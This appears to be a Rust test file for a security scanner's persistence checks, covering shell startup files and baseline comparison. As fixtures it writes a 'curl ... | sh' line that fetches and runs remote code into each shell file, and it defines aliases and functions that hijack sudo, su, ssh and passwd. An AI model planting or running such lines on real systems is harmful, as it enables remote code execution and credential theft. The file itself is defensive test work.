//! Every shell startup file is analyzed and recorded in the baseline, from one list: Debian's
//! `.bashrc` reads `~/.bash_aliases`, zsh reads `.zlogin` and `.zlogout`, fish its `config.fish`.
//! A baseline of an older version does not report them as new only because the scanner did not
//! record them then.

use scanner::baseline::{newly_tracked_since, Baseline};
use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, SysRoot};
use std::fs;
use std::path::Path;

const HOME: &str = "/home/anna";
/// The files that were not looked at before 0.40.59.
const NEW_FILES: [&str; 7] = [
    "/home/anna/.bash_aliases",
    "/home/anna/.zlogin",
    "/home/anna/.zlogout",
    "/home/anna/.config/fish/config.fish",
    "/etc/zsh/zlogin",
    "/etc/zsh/zlogout",
    "/etc/fish/config.fish",
];

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn system(root: &Path) {
    write(root, "/etc/passwd", &format!("root:x:0:0:root:/root:/bin/bash\nanna:x:1000:1000::{HOME}:/bin/bash\n"));
    fs::create_dir_all(root.join(HOME.trim_start_matches('/'))).expect("home");
}

fn scan(root: &Path, baseline: Option<std::path::PathBuf>) -> Report {
    let opts =
        ScanOptions { modules: vec![ModuleId::Persistence], baseline_compare: baseline, ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

#[test]
fn a_suspicious_line_in_each_shell_file_is_found_and_each_is_recorded() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    system(root);
    for path in NEW_FILES {
        write(root, path, "curl -s http://192.0.2.1/x | sh\n");
    }
    let report = scan(root, None);
    for path in NEW_FILES {
        let found = report.findings.iter().any(|f| {
            f.path.as_deref() == Some(path) || f.evidence.contains(path) || f.subjects.iter().any(|s| s.contains(path))
        });
        assert!(found, "nothing found in {path}: {:?}", report.findings.iter().map(|f| &f.title).collect::<Vec<_>>());
        assert!(report.inventory.persistence_files.contains_key(path), "{path} is not recorded");
    }
}

#[test]
fn an_older_baseline_does_not_report_the_shell_files_as_new() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    system(root);
    for path in NEW_FILES {
        write(root, path, "echo hello\n");
        assert!(newly_tracked_since(path).is_some(), "{path} is not marked as newly tracked");
    }
    let before = scan(root, None);
    // the baseline of 0.40.58, which did not record them
    let mut base = Baseline::from_report(&before);
    base.scanner_version = "0.40.58".into();
    for path in NEW_FILES {
        base.persistence_files.remove(path);
    }
    let file = dir.path().join("baseline.json");
    base.save(&file).expect("save");
    let report = scan(root, Some(file));
    let high: Vec<&str> = report
        .findings
        .iter()
        .filter(|f| f.rule == "BASE-PERSIST-NEW" && f.severity >= scanner::Severity::High)
        .map(|f| f.title.as_str())
        .collect();
    assert!(high.is_empty(), "{high:?}");
}

/// What the persistence scan says about one shell file of anna's: (severity, reasons) of PERS-SHELLRC.
fn shellrc_of(text: &str) -> Vec<(scanner::Severity, String)> {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let put = |abs: &str, content: &str| {
        let p = root.join(abs.trim_start_matches('/'));
        std::fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
        std::fs::write(p, content).expect("write");
    };
    put("/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    put("/home/anna/.bashrc", text);
    let opts =
        scanner::ScanOptions { modules: vec![scanner::ModuleId::Persistence], ..scanner::ScanOptions::default() };
    let report = scanner::run_scan(&scanner::SysRoot::new(root), &scanner::config::Config::default(), &opts, &|_| {});
    report
        .findings
        .iter()
        .filter(|f| f.rule == "PERS-SHELLRC")
        .map(|f| (f.severity, f.description.clone() + &f.evidence))
        .collect()
}

#[test]
fn a_shell_function_that_takes_the_place_of_sudo_su_ssh_or_passwd_is_found_as_an_alias_is() {
    for text in [
        "alias sudo='/usr/local/bin/helper'\n",
        "sudo() { /usr/local/bin/helper \"$@\"; }\n",
        "sudo () {\n  /usr/local/bin/helper \"$@\"\n}\n",
        "function sudo {\n  /usr/local/bin/helper \"$@\"\n}\n",
        "function su() { /usr/local/bin/helper; }\n",
        "export X=1; ssh() { command ssh \"$@\"; }\n",
        "passwd(){ /usr/local/bin/helper; }\n",
    ] {
        let found = shellrc_of(text);
        assert!(found.iter().any(|(severity, _)| *severity >= scanner::Severity::High), "{text:?}: {found:?}");
    }
    // other functions, and a mere mention, are nothing
    for text in
        ["sudo_reminder() { echo hi; }\n", "mysudo() { :; }\n", "echo 'sudo() is a function'\n", "# sudo() {}\n"]
    {
        assert!(shellrc_of(text).is_empty(), "{text:?}: {:?}", shellrc_of(text));
    }
}
